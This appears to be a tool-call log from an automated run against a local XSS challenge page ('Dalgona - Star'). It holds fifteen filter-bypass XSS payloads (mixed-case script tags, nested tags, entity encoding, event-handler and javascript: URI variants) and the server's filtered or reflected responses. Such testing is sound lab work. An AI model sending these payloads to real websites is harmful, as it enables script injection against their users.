# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: batch_bypass_payloads_15
- **Call ID**: 3Io8WsOVyjRXa3ak9A8ZPjoA27x

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32824
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E
    /page?name=%3CIMG%20SRC%3Dx%20OnErRoR%3Dalert%28%27XSS%27%29%3E
    /page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B
    /page?name=%26%2360%3Bsvg%26%2347%3Bonload%26%2361%3Balert%28%27XSS%27%29%26%2362%3B
    /page?name=%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscr%3C%2Fscript%3Eipt%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E%0A
    /page?name=%3Ca%20href%3D%22jav%26%23x09%3Bascript%3Aalert%28%27XSS%27%29%22%3Eclick%3C%2Fa%3E
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cmarquee%20onstart%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Ciframe%20src%3Djavascript%3Aalert%28%27XSS%27%29%3E
    /page?name=%3Cselect%20autofocus%20onchange%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Ctextarea%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 15
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/15] /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E -> Status: 200, Size: 920 bytes
[info] [3/15] /page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B -> Status: 200, Size: 949 bytes
[info] [5/15] /page?name=%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscr%3C%2Fscript%3Eipt%3E -> Status: 200, Size: 928 bytes
[info] [2/15] /page?name=%3CIMG%20SRC%3Dx%20OnErRoR%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [4/15] /page?name=%26%2360%3Bsvg%26%2347%3Bonload%26%2361%3Balert%28%27XSS%27%29%26%2362%3B -> Status: 200, Size: 949 bytes
[info] [6/15] /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E%0A -> Status: 200, Size: 909 bytes
[info] [8/15] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 910 bytes
[info] [7/15] /page?name=%3Ca%20href%3D%22jav%26%23x09%3Bascript%3Aalert%28%27XSS%27%29%22%3Eclick%3C%2Fa%3E -> Status: 200, Size: 913 bytes
[info] [10/15] /page?name=%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [9/15] /page?name=%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [11/15] /page?name=%3Cmarquee%20onstart%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [12/15] /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 934 bytes
[info] [14/15] /page?name=%3Cselect%20autofocus%20onchange%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [13/15] /page?name=%3Ciframe%20src%3Djavascript%3Aalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [15/15] /page?name=%3Ctextarea%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] === Batch Request Summary ===
[info] Total: 15, Success: 15, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-238832835.txt
[info] === Batch HTTP Request Results ===
Total Requests: 15
Successful: 15
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E
Status: 200
Size: 920 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    alert('XSS')
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B
Status: 200
Size: 949 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 949


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    &lt;script&gt;alert('XSS')&lt;/script&gt;
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cscr%3Cscript%3Eipt%3Ealert%28%27XSS%27%29%3C%2Fscr%3C%2Fscript%3Eipt%3E
Status: 200
Size: 928 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 928


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    ipt>alert('XSS')ipt>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3CIMG%20SRC%3Dx%20OnErRoR%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%26%2360%3Bsvg%26%2347%3Bonload%26%2361%3Balert%28%27XSS%27%29%26%2362%3B
Status: 200
Size: 949 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 949


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    &#60;svg&#47;onload&#61;alert('XSS')&#62;
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E%0A
Status: 200
Size: 909 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 909


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    

                </form>
            </div>
        </div>
    </html>


--- Request #8 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 910 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 910


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    ">
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=%3Ca%20href%3D%22jav%26%23x09%3Bascript%3Aalert%28%27XSS%27%29%22%3Eclick%3C%2Fa%3E
Status: 200
Size: 913 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 913


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    click
                </form>
            </div>
        </div>
    </html>


--- Request #10 ---
Path: /page?name=%3Cdetails%20open%20ontoggle%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #9 ---
Path: /page?name=%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #11 ---
Path: /page?name=%3Cmarquee%20onstart%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #12 ---
Path: /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 934 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 934


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <body onload=alert('XSS')>
                </form>
            </div>
        </div>
    </html>


--- Request #14 ---
Path: /page?name=%3Cselect%20autofocus%20onchange%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #13 ---
Path: /page?name=%3Ciframe%20src%3Djavascript%3Aalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #15 ---
Path: /page?name=%3Ctextarea%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:13:16 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3...   200      920       
[info] 3      /page?name=%26lt%3Bscript%26gt%3Balert%28%27X...   200      949       
[info] 5      /page?name=%3Cscr%3Cscript%3Eipt%3Ealert%28%2...   200      928       
[info] 2      /page?name=%3CIMG%20SRC%3Dx%20OnErRoR%3Dalert...   200      918       
[info] 4      /page?name=%26%2360%3Bsvg%26%2347%3Bonload%26...   200      949       
[info] 6      /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert...   200      909       
[info] 8      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      910       
[info] 7      /page?name=%3Ca%20href%3D%22jav%26%23x09%3Bas...   200      913       
[info] 10     /page?name=%3Cdetails%20open%20ontoggle%3Dale...   200      918       
[info] 9      /page?name=%3Cinput%20autofocus%20onfocus%3Da...   200      918       
[info] 11     /page?name=%3Cmarquee%20onstart%3Dalert%28%27...   200      918       
[info] 12     /page?name=%3Cbody%20onload%3Dalert%28%27XSS%...   200      934       
[info] 14     /page?name=%3Cselect%20autofocus%20onchange%3...   200      918       
[info] 13     /page?name=%3Ciframe%20src%3Djavascript%3Aale...   200      918       
[info] 15     /page?name=%3Ctextarea%20autofocus%20onfocus%...   200      918       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
